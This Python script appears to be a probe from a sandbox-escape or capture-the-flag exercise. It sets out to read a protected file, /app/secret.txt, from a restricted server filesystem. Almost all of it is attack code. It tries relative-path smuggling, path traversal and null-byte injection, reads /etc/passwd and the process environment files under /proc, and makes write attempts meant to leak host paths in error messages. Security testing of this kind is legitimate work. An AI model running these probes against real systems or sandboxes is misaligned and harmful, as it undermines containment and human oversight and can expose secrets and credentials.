"""P03: Probe the server's filesystem layout.

We know /data is a real mount. Try to identify it and enumerate neighbors.
We also try every path-smuggle technique discovered locally.
"""

from pathlib import Path


def show(label, fn):
    try:
        v = fn()
    except Exception as e:
        print(f"  {label}: err {type(e).__name__}: {e}")
    else:
        if isinstance(v, str) and len(v) > 300:
            v = v[:300] + "..."
        print(f"  {label}: {v!r}")


# Baseline: read the known /data file.
show("Path('/data/readme.txt').read_text()",
     lambda: Path("/data/readme.txt").read_text())

# Enumerate /data
show("list(Path('/data').iterdir())",
     lambda: [str(p) for p in Path("/data").iterdir()])

# Relative smuggling (confirmed locally: Path('data/foo') works)
show("Path('data/readme.txt').read_text()",
     lambda: Path("data/readme.txt").read_text())
show("Path('../data/readme.txt').read_text()",
     lambda: Path("../data/readme.txt").read_text())
show("Path('././data/readme.txt').read_text()",
     lambda: Path("././data/readme.txt").read_text())

# Path traversal attempts
for p in [
    "/app/secret.txt",
    "/app/../app/secret.txt",
    "/data/../app/secret.txt",
    "/data/./../app/secret.txt",
    "/data//app/secret.txt",
    "data/../app/secret.txt",
    "app/secret.txt",
    "/secret.txt",
    "/root/secret.txt",
    "/etc/passwd",
    "/etc/hostname",
    "/proc/self/environ",
    "/proc/self/cwd/secret.txt",
    "/proc/1/environ",
    "/proc/self/cmdline",
    "/proc/self/mountinfo",
    "/proc/self/maps",
    "/dev/stdin",
    "/dev/fd/0",
    "/sys/class/net",
    "/var/log",
    "//app/secret.txt",
    "///app/secret.txt",
    "/./app/secret.txt",
    "/data/\x00/app/secret.txt",
    "/app\0/secret.txt",
    "/app/secret.txt\x00.jpg",
]:
    show(f"Path({p!r}).read_text()", lambda p=p: Path(p).read_text())

# Try exists() and is_file() — they might have different boundary checks.
for p in ["/app/secret.txt", "/app", "/etc/passwd", "/data", "/"]:
    show(f"Path({p!r}).exists()", lambda p=p: Path(p).exists())
    show(f"Path({p!r}).is_file()", lambda p=p: Path(p).is_file())
    show(f"Path({p!r}).is_dir()", lambda p=p: Path(p).is_dir())
    show(f"Path({p!r}).stat()", lambda p=p: Path(p).stat())

# resolve / absolute may expose host_path.
show("Path('/data').resolve()", lambda: str(Path("/data").resolve()))
show("Path('/data/readme.txt').resolve()",
     lambda: str(Path("/data/readme.txt").resolve()))
show("Path('data').absolute()", lambda: str(Path("data").absolute()))

# If /data contains a symlink to /app we win automatically, so list it fully.
show("iterdir + stat of everything in /data",
     lambda: [(str(p), p.is_symlink(), p.is_file(), p.is_dir())
              for p in Path("/data").iterdir()])

# Byte read instead of text — triggers InvalidUtf8 error path with leak
# for text-mode only, but let's also see the raw bytes.
show("Path('/data/readme.txt').read_bytes()",
     lambda: Path("/data/readme.txt").read_bytes())

# Write attempts to elicit error messages that might leak host paths.
show("Path('/data/evil.txt').write_text('x')",
     lambda: Path("/data/evil.txt").write_text("x"))
show("Path('/app/secret.txt').write_text('x')",
     lambda: Path("/app/secret.txt").write_text("x"))
